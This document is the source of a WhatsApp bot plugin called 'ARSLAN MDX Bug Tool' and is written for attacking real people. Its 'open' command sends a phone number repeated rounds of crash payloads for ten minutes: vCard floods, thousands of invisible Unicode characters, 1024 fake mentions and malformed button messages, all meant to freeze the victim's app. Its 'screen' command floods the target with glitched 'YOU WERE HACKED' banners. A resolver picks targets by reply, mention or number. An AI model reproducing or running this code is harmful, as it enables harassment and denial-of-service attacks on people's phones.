/**
 * ═══════════════════════════════════════════════════════════
 *  💀 BUGS2.JS — ARSLAN MDX Advanced Bug Tool v1.0
 *  ESM | ctx-based | Premium UI
 *  Commands:
 *   .arslanbug        — help menu
 *   .arslanbug open   — WhatsApp open crash (10 min loop)
 *   .arslanbug screen — "You were hacked" screen flood (5 min)
 *   .arslanbug stop   — stop all running attacks
 * ═══════════════════════════════════════════════════════════
 */

import { delay, proto } from "@whiskeysockets/baileys";
import { logger } from "../utils/logger.js";

const log = {
  bug: (...a) => logger.info(...a),
  ok:  (...a) => logger.success(...a),
  err: (...a) => logger.error(...a),
};

// ════════════════════════════════════════════════════════════
//  ACTIVE ATTACK TRACKER  (jid → AbortController)
// ════════════════════════════════════════════════════════════
const running = new Map();

function startAttack(jid) {
  stopAttack(jid);               // cancel previous if any
  const ctrl = new AbortController();
  running.set(jid, ctrl);
  return ctrl.signal;
}

function stopAttack(jid) {
  if (running.has(jid)) {
    running.get(jid).abort();
    running.delete(jid);
    return true;
  }
  return false;
}

function allStop() {
  for (const [, ctrl] of running) ctrl.abort();
  running.clear();
}

// ════════════════════════════════════════════════════════════
//  PAYLOAD HELPERS
// ════════════════════════════════════════════════════════════

// Zero-width / invisible char string
const UPOOL = [
  "​","‌","‍","⁠","﻿","­",
  "᠎","͏","ᅟ","ᅠ","឴","឵",
  "ㅤ","\u0000","‎","‏","‪","‬",
  " "," ","⁡","⁢","⁣","⁤",
];
const crashStr = (n = 9999) =>
  Array.from({ length: n }, (_, i) => UPOOL[i % UPOOL.length]).join("");

// Glitch combining chars
const GC = [
  "̀","́","̂","̃","̈","̇",
  "̲","̳","̴","̿","̐","̑",
  "̕","̗","̘","̙","̚","̥",
];
const glitch = (t, n = 20) =>
  t.split("").map(c =>
    c === " " ? c :
    c + Array.from({ length: n }, () => GC[Math.floor(Math.random() * GC.length)]).join("")
  ).join("");

// Hacked banner — heavy glitch version
const HACK_MSG = "YOU WERE HACKED BY ARSLAN MD";

// vCard with hacked display name
function hackedVcard(i) {
  return {
    vcard: [
      "BEGIN:VCARD","VERSION:3.0",
      `FN:${HACK_MSG}`,
      "ORG:ARSLAN MD;ArslaTechs;",
      `TEL;type=CELL;waid=923${String(i).padStart(9,"0")}:+923${String(i).padStart(9,"0")}`,
      "END:VCARD",
    ].join("\n"),
    displayName: HACK_MSG,
  };
}

// 100 vcards all saying HACKED
const HACKED_VCARDS = Array.from({ length: 100 }, (_, i) => hackedVcard(i));

// ════════════════════════════════════════════════════════════
//  ATTACK 1: arslanbug open
//  Goal: WhatsApp crash on open — repeated heavy payload bursts
//  every 5-10 seconds for 10 minutes
//  Technique:
//    - vcard flood (100 contacts each named ARSLAN MD)
//    - poll with 20 crash options
//    - 1024 fake-mention message
//    - malformed button message
//    - unicode overflow text
//  On re-open WA tries to render all these → lag/freeze loop
// ════════════════════════════════════════════════════════════
const fakeJids = (n = 1024) =>
  Array.from({ length: n }, (_, i) =>
    `923${String(i).padStart(9,"0")}@s.whatsapp.net`
  );

const pollCrash = () => ({
  poll: {
    name: glitch("⚡ ARSLAN MD SYSTEM", 8),
    values: Array.from({ length: 20 }, (_, i) => `${crashStr(80)}__${i}`),
    selectableCount: 20,
  },
});

const mentionCrash = (sock, jid) => {
  const jids = fakeJids(1024);
  return sock.sendMessage(jid, {
    text: crashStr(300) + jids.map(j => "@" + j.split("@")[0]).join(" "),
    mentions: jids,
  });
};

const blankWebp = Buffer.from(
  "UklGRlYAAABXRUJQVlA4IEoAAADQAQCdASoBAAEAAUAmJZQCdAEO/gHOAAD++P///////////////////////wA=",
  "base64"
);

const buttonCrash = () => ({
  viewOnceMessage: {
    message: {
      buttonsMessage: {
        contentText: crashStr(300),
        footerText: "ARSLAN MD | ArslaTechs",
        buttons: Array.from({ length: 20 }, (_, i) => ({
          buttonId: `btn_${i}_${crashStr(30)}`,
          buttonText: { displayText: `${crashStr(30)}_${i}` },
          type: 1,
        })),
        headerType: 1,
      },
    },
  },
});

async function oneOpenCrashRound(sock, jid, signal) {
  if (signal.aborted) return;

  // 1. vCard flood — 100 contacts all "HACKED BY ARSLAN MD"
  await sock.sendMessage(jid, {
    contacts: {
      displayName: HACK_MSG,
      contacts: HACKED_VCARDS,
    },
  });
  if (signal.aborted) return;
  await delay(400);

  // 2. Poll with crash options
  await sock.sendMessage(jid, pollCrash());
  if (signal.aborted) return;
  await delay(300);

  // 3. 1024 fake mentions
  await mentionCrash(sock, jid);
  if (signal.aborted) return;
  await delay(400);

  // 4. Button crash
  await sock.sendMessage(jid, buttonCrash());
  if (signal.aborted) return;
  await delay(300);

  // 5. Unicode overflow text
  await sock.sendMessage(jid, { text: crashStr(9999) });
  if (signal.aborted) return;
  await delay(300);

  // 6. Location with crash name
  await sock.sendMessage(jid, {
    location: {
      degreesLatitude: 31.5204 + Math.random() * 0.1,
      degreesLongitude: 74.3587 + Math.random() * 0.1,
      name: crashStr(500) + "⚡ARSLAN MD",
      address: "ARSLAN MDX Bug Tool — ArslaTechs",
    },
  });
}

// 10 minutes = 600 seconds
// Round every ~8 seconds = ~75 rounds
const OPEN_DURATION_MS  = 10 * 60 * 1000;
const OPEN_ROUND_GAP_MS = 8_000;

async function attackOpen(sock, jid, signal) {
  log.bug(`[BUGS2:open] start → ${jid}`);
  const end = Date.now() + OPEN_DURATION_MS;
  let round = 0;

  while (!signal.aborted && Date.now() < end) {
    round++;
    log.bug(`[BUGS2:open] round ${round}`);
    try {
      await oneOpenCrashRound(sock, jid, signal);
    } catch (e) {
      log.err(`[BUGS2:open] round ${round} error: ${e.message}`);
    }
    if (!signal.aborted) await delay(OPEN_ROUND_GAP_MS);
  }
  log.ok(`[BUGS2:open] done — ${round} rounds`);
}

// ════════════════════════════════════════════════════════════
//  ATTACK 2: arslanbug screen
//  Goal: "YOU WERE HACKED BY ARSLAN MD" stays on target screen
//  for ~5 minutes
//  Technique:
//    - 180 rapid-fire text messages with heavy glitch + banner
//    - vCard flood with HACKED display name (renders in notification)
//    - Each msg different glitch pattern so they look different
//    - Sent every 1.5s = fills notification shade + chat screen
// ════════════════════════════════════════════════════════════

const SCREEN_DURATION_MS = 5 * 60 * 1000;   // 5 minutes
const SCREEN_DELAY_MS    = 1_500;            // 1.5s between messages
// 5*60/1.5 = 200 messages

const SCREEN_BASES = [
  "🔴 YOU WERE HACKED BY ARSLAN MD 🔴",
  "⚠️ HACKED BY ARSLAN MD ⚠️",
  "💀 ARSLAN MD WAS HERE 💀",
  "⛔ SYSTEM COMPROMISED — ARSLAN MD ⛔",
  "🚨 SECURITY BREACH BY ARSLAN MD 🚨",
  "☠️ YOUR DEVICE IS OWNED BY ARSLAN MD ☠️",
  "🧨 ARSLAN MDX — ArslaTechs 🧨",
  "👿 YOU GOT HACKED BY ARSLAN MD 👿",
];

function screenMsg(i) {
  const base = SCREEN_BASES[i % SCREEN_BASES.length];
  const intensity = 8 + (i % 10);
  return (
    glitch(base, intensity) + "\n\n" +
    "━━━━━━━━━━━━━━━━━━━━\n" +
    glitch("ARSLAN MD | ArslaTechs", 12) + "\n" +
    "━━━━━━━━━━━━━━━━━━━━\n" +
    crashStr(100)
  );
}

async function attackScreen(sock, jid, signal) {
  log.bug(`[BUGS2:screen] start → ${jid}`);
  const end = Date.now() + SCREEN_DURATION_MS;
  let i = 0;

  // kick off with vcard flood so notification shows HACKED name
  await sock.sendMessage(jid, {
    contacts: { displayName: HACK_MSG, contacts: HACKED_VCARDS },
  }).catch(() => {});

  while (!signal.aborted && Date.now() < end) {
    try {
      await sock.sendMessage(jid, { text: screenMsg(i) });
    } catch (e) {
      log.err(`[BUGS2:screen] msg ${i} err: ${e.message}`);
    }
    i++;
    if (!signal.aborted) await delay(SCREEN_DELAY_MS);
  }
  log.ok(`[BUGS2:screen] done — ${i} messages`);
}

// ════════════════════════════════════════════════════════════
//  TARGET RESOLVER
//  Priority:
//    1. Reply (quoted message) — most common use case
//    2. @mention in text
//    3. Number in args (spaced e.g. +92 307 xxxxxxx)
//    4. sender fallback
// ════════════════════════════════════════════════════════════
function resolveTarget(ctx) {
  const m = ctx.msg?.message;

  // dig contextInfo from any message type
  const ctxInfo =
    m?.extendedTextMessage?.contextInfo ||
    m?.imageMessage?.contextInfo        ||
    m?.videoMessage?.contextInfo        ||
    m?.audioMessage?.contextInfo        ||
    m?.documentMessage?.contextInfo     ||
    m?.stickerMessage?.contextInfo      ||
    {};

  // 1. QUOTED / REPLY — participant = sender of the quoted msg
  //    in group: ctxInfo.participant = their jid
  //    in DM:    ctxInfo.remoteJid  = their jid (but could be group jid too)
  const participant = ctxInfo?.participant;
  if (participant && !participant.endsWith("@g.us")) {
    return participant;
  }
  // DM reply fallback — remoteJid is the person we're replying to
  const quotedRemote = ctxInfo?.remoteJid;
  if (quotedRemote && !quotedRemote.endsWith("@g.us")) {
    return quotedRemote;
  }

  // 2. @mention in the text
  const mentioned = ctxInfo?.mentionedJid;
  if (Array.isArray(mentioned) && mentioned.length) return mentioned[0];

  // 3. number in args — handles spaced (+92 307 9046859) and plain
  const args = ctx.args || [];
  const joined = args.slice(1).join("").replace(/[^\d]/g, "");
  if (joined.length >= 7 && joined.length <= 15) return joined + "@s.whatsapp.net";

  const numArg = args.find(a => /^\d{7,15}$/.test(a));
  if (numArg) return numArg + "@s.whatsapp.net";

  // 4. sender fallback
  return ctx.sender;
}

// ════════════════════════════════════════════════════════════
//  UI
// ════════════════════════════════════════════════════════════
const D = "─────────────────────";
const F = `\n> 💫 _Powered By *ARSLAN MD* | ArslaTechs_ 💫`;

const helpMenu = (prefix) =>
`╔═══════════════════════╗
║  💀 *ARSLAN MDX BUG TOOL v2* 💀  ║
╚═══════════════════════╝

> 🔴 *CRASH ATTACKS*
> ${D}
> 🔥 \`${prefix}arslanbug open @tag\`
> ┗ WhatsApp open hote hi crash — *10 min loop*

> 👿 \`${prefix}arslanbug screen @tag\`
> ┗ Screen prr "HACKED BY ARSLAN MD" — *5 min flood*

> ⛔ \`${prefix}arslanbug stop\`
> ┗ Sab attacks band karo

> ${D}
> 📌 *Target Options:*
> • \`@mention\` — group me mention karo
> • Reply kisi bhi message ko
> • Number: \`.arslanbug open 923001234567\`
${F}`;

// ════════════════════════════════════════════════════════════
//  PLUGIN EXPORT
// ════════════════════════════════════════════════════════════
export const pluginName = {
  name: "arslanbug",
  aliases: ["abug", "arslan-bug", "bug2"],

  async run(ctx) {
    const { sock, prefix, sender, reply, react } = ctx;
    const sub = (ctx.args?.[0] || "").toLowerCase();

    // ── help ─────────────────────────────────────────────
    if (!sub || sub === "help") {
      return reply(helpMenu(prefix));
    }

    // ── stop ─────────────────────────────────────────────
    if (sub === "stop") {
      const count = running.size;
      allStop();
      await react("✅");
      return reply(
        `> ✅ *Stopped*\n> ${D}\n` +
        `> ${count} active attack${count !== 1 ? "s" : ""} cancel ki gai.\n${F}`
      );
    }

    // ── open / screen ─────────────────────────────────────
    if (sub === "open" || sub === "screen") {
      const target = resolveTarget(ctx);

      if (!target) {
        return reply(
          `> ❌ *No Target*\n> ${D}\n` +
          `> @mention, reply, ya number do.\n${F}`
        );
      }

      const isOpen   = sub === "open";
      const duration = isOpen ? "10 mints" : "5 mints";
      const label    = isOpen ? "WhatsApp Open Crash" : "Screen Hacked Flood";

      await react("🔄");
      await reply(
        `> 💀 *${label}*\n> ${D}\n` +
        `> 🎯 Target: \`${target.split("@")[0]}\`\n` +
        `> ⏱️ Duration: *${duration}*\n` +
        `> ⚡ Attack shuru — \`${prefix}arslanbug stop\` se band karo\n${F}`
      );

      const signal = startAttack(target);

      // fire & forget — don't await so bot stays responsive
      (isOpen ? attackOpen : attackScreen)(sock, target, signal)
        .then(() => {
          if (!signal.aborted) {
            running.delete(target);
            sock.sendMessage(sender, {
              text:
                `> ✅ *Attack Complete*\n> ${D}\n` +
                `> Target: \`${target.split("@")[0]}\`\n` +
                `> ${label} khatam.\n${F}`,
            }).catch(() => {});
          }
        })
        .catch(e => log.err(`[BUGS2] attack error: ${e.message}`));

      log.bug(`[BUGS2] ${sub} attack on ${target}`);
      return;
    }

    // ── unknown sub-command ───────────────────────────────
    return reply(
      `> ❓ *Unknown Command*\n> ${D}\n` +
      `> \`${prefix}arslanbug help\` check karo.\n${F}`
    );
  },
};
